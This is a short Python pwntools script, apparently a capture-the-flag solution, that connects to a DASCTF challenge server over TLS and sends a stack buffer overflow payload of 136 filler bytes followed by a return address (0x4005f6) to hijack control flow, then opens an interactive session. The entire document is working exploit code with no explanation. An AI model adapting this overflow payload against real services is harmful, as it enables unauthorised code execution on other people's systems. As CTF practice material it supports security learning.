from pwn import*
p=remote("243181ea830403a1f635f26d.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="243181ea830403a1f635f26d.tcp-ctf2.dasctf.com")
payload=b'A'*136+p64(0x4005f6)
p.sendline(payload)
p.interactive()
